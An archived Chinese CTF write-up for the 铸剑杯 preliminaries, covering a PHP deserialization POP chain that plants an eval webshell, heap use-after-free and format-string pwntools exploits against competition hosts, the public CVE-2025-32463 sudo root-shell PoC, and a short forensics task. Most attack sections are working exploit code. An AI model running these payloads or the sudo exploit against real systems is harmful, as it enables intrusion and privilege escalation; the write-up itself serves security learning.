---
title: 铸剑杯 预选赛 WP
author: enoch
blog_name: ENOCH-lyn Blog
blog_url: https://enoch.host/
source_url: https://enoch.host/archives/zjb-2025-pre-wp
published_at: '2025-11-26'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- wp
summary: CloudEver战队WP 战队排名：12 WEB 浅析PHP原生类 题目提供了一个反序列化入口 @unserialize($_GET
license: 版权归原作者所有
content_hash: sha256:7f1c964e67da1c75d10c612aa9930eb5716261438db5838ab094ee1a7abeded4
---

> **原文标题**：铸剑杯 预选赛 WP
> **作者 / 博客**：enoch（[ENOCH-lyn Blog](https://enoch.host/)）
> **原文链接**：<https://enoch.host/archives/zjb-2025-pre-wp>
> **发布日期**：2025-11-26 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

发表于
*2025-11-26*

更新于
*2025-11-
26*

作者
*ENOCH*

*35~45 分钟*
阅读

> CloudEver战队WP

战队排名：12

![](./images/01.webp)

# **WEB**

## **浅析PHP原生类**

题目提供了一个反序列化入口 `@unserialize($_GET['data']);`，主要包含两个类：

- `install` 类：

  - `__wakeup`: `echo` 属性，可触发 `__toString`。
  - `__toString`: 将属性作为函数调用，可触发 `__invoke`。
  - `__destruct`: 检查 `install.lock`。若不存在，则将属性写入 `config.php`。
- `Until` 类：

  - `__invoke` / `write`: 实例化任意类并调用 `open` 方法。

我们采用**单对象嵌套**策略，一次请求完成“删锁”和“写 Shell”。

利用 PHP 原生类 `ZipArchive` 的 `open` 方法覆盖模式 (`ZipArchive::OVERWRITE = 8`) 来清空或破坏 `install.lock`，从而绕过 `file_exists` 检查。

POP 链条：

`install::__wakeup (入口) -> install::__toString (中间层) -> Until::__invoke -> ZipArchive::open (删锁)`

题目在 __destruct 中将 $password 进行了 md5() 处理，导致直接在顶层对象写入 Shell 失败。

当外层 install 对象将内层对象序列化写入文件时，内层对象的属性（包括 $password）会以明文形式保留在序列化字符串中，从而绕过 MD5 破坏。

```php
<?php
class install {
    private $username;
    private $password;

    public function __construct($username, $password) {
        $this->username = $username;
        $this->password = $password;
    }
}
​
class Until {
    public $a;
    public $b;
    public $c;
}
​
// 1. 构造底层执行器：利用 ZipArchive 破坏锁文件
$until = new Until();
$until->a = "ZipArchive";
$until->b = "install.lock";
$until->c = 8; // OVERWRITE 模式
​
// 2. 构造中间层：既触发调用，又携带 Webshell
// - username: 放入 $until 对象，当被上层 echo 时，触发 invoke
// - password: 因为它在内层，序列化时保留明文，不会被外层的 md5 破坏
$shell = '<?php @eval($_POST["cmd"]);?>';
$middle = new install($until, $shell);
​
// 3. 构造顶层：入口
// - username: 放入 $middle，__wakeup 时 echo 它，启动整个链条
$payload = new install($middle, "ignored");
​
// 输出 Payload
echo urlencode(serialize($payload));
?>
```

运行后发送为data然后打开config.php即可得到shell

# **PWN**

## **我不吃牛肉**

程序不让你直接选功能（1.Add, 2.Del...），而是让你输入一个数，它用这个数做种子 (srand) 算出一个随机数，随机决定给你哪个功能

我们在本地用 Python 模拟 C 语言的 rand() 算法，穷举出 4 个特定的种子，分别对应 Add、Delete、Edit、Show。这样我们就把“随机菜单”变成了“固定菜单”。

申请一个大块 (0x100)，释放它。因为太大进不了 Fastbin，它会进入 Unsorted Bin。

Unsorted Bin 的第一个块，其 fd 指针会指向 Libc 中的 main_arena 区域。

利用 **UAF (Use-After-Free)** 漏洞，用 Show 功能把这个已释放块的内容打印出来。

计算偏移，得到 Libc 的基地址

申请一个小块 (0x60)，释放它进入 Fastbin

利用 UAF 的 Edit 功能，修改这个空闲块的 fd 指针

我们将 fd 指向 __malloc_hook - 0x23

连续申请两次。第二次申请到的就是 __malloc_hook 所在的内存区域

利用 Edit 功能，把 __malloc_hook 的值覆盖为 system 函数的地址

最后在 Libc 里找到字符串 /bin/sh 的地址。

调用 Add 功能（内部调用 malloc）

exp

```python
from pwn import *
from ctypes import *
import sys
​
binary_name = './pwn'
libc_name = './libc.so.6'
​
context.os = 'linux'
context.arch = 'amd64'
context.log_level = 'debug'
​
elf = ELF(binary_name)
libc = ELF(libc_name)
clib = cdll.LoadLibrary(libc_name)
​
​
#p = process(binary_name)
p=remote("113.201.14.253",59786)
log.info("[-] 正在计算随机数种子...")
​
seeds = {}
for i in range(10000):
    if len(seeds) == 4:
        break
    clib.srand(i)
    val = clib.rand()
​
    choice = (val % 4) + 1
    if choice not in seeds:
        seeds[choice] = i
​
log.success(f"种子计算完毕: {seeds}")
​
def exec_menu(choice_id):
    p.recvuntil(b"choice:\n")
    p.sendline(str(seeds[choice_id]).encode())
​
def add(idx, size):
    exec_menu(1)
    p.recvuntil(b"index:\n")
    p.sendline(str(idx).encode())
    p.recvuntil(b"size:\n")
    p.sendline(str(size).encode())
​
def delete(idx):
    exec_menu(2)
    p.recvuntil(b"index:\n")
    p.sendline(str(idx).encode())
​
def edit(idx, content):
    exec_menu(3)
    p.recvuntil(b"index:\n")
    p.sendline(str(idx).encode())
    p.recvuntil(b"length:\n")
    p.sendline(str(len(content)).encode())
    p.recvuntil(b"content:\n")
    p.send(content)
​
def show(idx):
    exec_menu(4)
    p.recvuntil(b"index:\n")
    p.sendline(str(idx).encode())
​
​
add(0, 0x100)
add(1, 0x60)
​
​
delete(0)
​
​
show(0)
​
leak = u64(p.recv(6).ljust(8, b'\x00'))
log.info(f"Leak Address: {hex(leak)}")
​
​
libc_base = leak - 88 - 0x10 - libc.symbols['__malloc_hook']
​
log.success(f"Libc Base: {hex(libc_base)}")
libc.address = libc_base
fake_chunk = libc.symbols['__malloc_hook'] - 0x23
log.info(f"Target Fake Chunk: {hex(fake_chunk)}")
add(2, 0x60)
add(3, 0x60)
delete(2)
edit(2, p64(fake_chunk))
​
add(4, 0x60)
add(5, 0x60)
​
system_addr = libc.symbols['system']
payload = b'a' * 0x13 + p64(system_addr)
edit(5, payload)
bin_sh_addr = next(libc.search(b"/bin/sh"))
log.info(f"/bin/sh addr: {hex(bin_sh_addr)}")
exec_menu(1)
p.recvuntil(b"index:\n")
p.sendline(b"7")
p.recvuntil(b"size:\n")
​
p.sendline(str(bin_sh_addr).encode())
​
p.interactive()
```

## **我最好的初代同事**

这道题存在后们函数success

由于只能输入 16 字节

我们利用栈上现有的指针,通过修改它们，让它们指向我们的目标，最后实现写入

把ret地址改到后门函数附近

程序继续运行，直到 talk_with_god 函数结束，执行 ret 指令，get shell

exp

```python
from pwn import *
import sys
​
binary_name = './fmt'
elf = ELF(binary_name)
context.binary = elf
context.log_level = 'debug'
context.arch = 'amd64'
​
#p = process(binary_name)
p = remote('113.201.14.253',48117)
​
BASE_STACK_OFFSET = 10
CHAIN_PTR_OFFSET = 14
RET_ADDR_OFFSET = 11
​
def pass_math_test():
    log.info("=== Starting Math Test ===")
    for i in range(5):
        try:
            p.recvuntil(b"what's ")
            data = p.recvuntil(b"\n", drop=True)
            parts = data.decode().split(' ')
            num1 = int(parts[0])
            num2 = int(parts[2])
            ans = num1 + num2
            p.sendline(str(ans).encode())
        except:
            pass
​
def exploit():
    pass_math_test()
    p.recvuntil(b"Cherish it")

    p.sendline(b"1")
    p.recvuntil(b"Input:\n")

    payload_1 = f"%{BASE_STACK_OFFSET}$p|%{RET_ADDR_OFFSET}$p".encode()
    p.send(payload_1)

    p.recvuntil(b"Your input:")
    out = p.recvuntil(b"[1]talk", drop=True)
    out = out.strip().split(b'\n')[0]

    leaks = out.split(b'|')
    stack_leak = int(leaks[0], 16)
    pie_leak = int(leaks[1], 16)

    pie_offset = pie_leak & 0xFFF
    elf.address = pie_leak - pie_offset
    success_addr = elf.symbols['success']
​
    target_ret_stack = stack_leak - 0x18
​
    log.success(f"Stack Leak         : {hex(stack_leak)}")
    log.success(f"Target RET Stack   : {hex(target_ret_stack)}")
    log.success(f"Success Addr       : {hex(success_addr)}")

    log.info("=== Step 2: Stack Pivot ===")
    p.sendline(b"1")
    p.recvuntil(b"Input:\n")

    target_lsb = target_ret_stack & 0xFF

    if target_lsb == 0:
        payload_2 = f"%{BASE_STACK_OFFSET}$hhn".encode()
    else:
        payload_2 = f"%{target_lsb}c%{BASE_STACK_OFFSET}$hhn".encode()

    p.send(payload_2)
    p.recvuntil(b"Your input:")
    p.recvuntil(b"[1]talk")
​
​
    log.info("=== Step 3: Overwrite RET ===")
    p.sendline(b"1")
    p.recvuntil(b"Input:\n")

    success_lsb = (success_addr + 5) & 0xFF

    log.info(f"Original Success LSB: {hex(success_addr & 0xFF)}")
    log.info(f"Aligned  Success LSB: {hex(success_lsb)}")

    if success_lsb == 0:
        payload_3 = f"%{CHAIN_PTR_OFFSET}$hhn".encode()
    else:
        payload_3 = f"%{success_lsb}c%{CHAIN_PTR_OFFSET}$hhn".encode()

    log.info(f"Payload 3: {payload_3}")

    p.send(payload_3)

    try:
        p.recvuntil(b"Is it fun", timeout=1)
        log.success("Exploit triggered! Enjoy your shell.")
    except:
        pass
​
    p.interactive()
​
if __name__ == "__main__":
    exploit()
```

# **GAME**

## **马里奥**

单纯通关即可

# **infoSEC**

## **最近还好吗**

Sudoers I/O plugin version 1.9.16p2 Sudoers audit plugin version 1.9.16p2

明显打CVE-2025-32463

使用exp 来自[CVE-2025-32463/exploit.sh at main · kh4sh3i/CVE-2025-32463](https://github.com/kh4sh3i/CVE-2025-32463/blob/main/exploit.sh)

```shellscript
#!/bin/bash
# sudo-chwoot.sh
# CVE-2025-32463 – Sudo EoP Exploit PoC by Rich Mirch
#                  @ Stratascale Cyber Research Unit (CRU)
STAGE=$(mktemp -d /tmp/sudowoot.stage.XXXXXX)
cd ${STAGE?} || exit 1
​
cat > woot1337.c<<EOF
#include <stdlib.h>
#include <unistd.h>
​
__attribute__((constructor)) void woot(void) {
  setreuid(0,0);
  setregid(0,0);
  chdir("/");
  execl("/bin/bash", "/bin/bash", NULL);
}
EOF
​
mkdir -p woot/etc libnss_
echo "passwd: /woot1337" > woot/etc/nsswitch.conf
cp /etc/group woot/etc
gcc -shared -fPIC -Wl,-init,woot -o libnss_/woot1337.so.2 woot1337.c
​
echo "woot!"
sudo -R woot woot
rm -rf ${STAGE?}
```

即可成功提权

# **CDF**

## **可恶的木马竟然伪装成我的朋友**

查询`banner_home.jpg`发现有一处长度从50428 变为了 37756

附近存在大量post jsp文件就是这里了

然后查找该log文件里的所有jsp

因为`.action`是java的，所以应该是jsp或者jspx之类的

然后找到`table.jsp/en.jsp/2.jsp`

所以第一题flag: `flag{2018-2-23/183.62.9.42/table.jsp-en.jsp-2.jsp}`

[wp](/categories/wp)

[wp](/tags/wp)

许可协议:
[CC BY 4.0](https://creativecommons.org/licenses/by/4.0/)

分享

### 相关文章

[6月 7, 2026

#### 京麒CTF2026 Web 出题小记

这次出了ColorNote和NoteBoard两道题 依旧被非预期，，， ColorNote本意是打悬空标记注入，使用utf-16编码绕过谷歌浏览器限制 但被CSSLeak给非预期了，在12s的bot窗口内按位泄露token，，， 下次应该把token改长一点（ 以下是出题时写的WP： ColorN](/archives/jqctf-2026)

[5月 11, 2026

#### ACTF 2026 web 部分

CTF越来越没意思了，已经几乎纯AI了 AI越强就越要防AI，于是题目愈发变难，人类也无能为力，最后还是交给AI 至于人类何去何从？希腊奶 12307 看 Dockerfile： COPY --chmod=0600 --chown=root:root flag /flag
...
chown roo](/archives/actf-2026-web)

[3月 15, 2026

#### DesCTF 2026 WP

一个小队去打，最终是拿了三等奖（总榜第五） Misc infrared_code 题目给了一段智能电视遥控器的红外指令数据，以及一张电视输入界面的截图 先看红外数据，可以发现里面大量重复出现几类命令码。结合附件里的电视型号资料，可以把几个关键按键对上： 16 对应 Up](/archives/desctf-2026-wp)

[下一篇

CyKor CTF 2025 dbchat wp](/archives/cykor-ctf-2025)
[上一篇

RCTF 2025 wp](/archives/rctf-2025-wp)
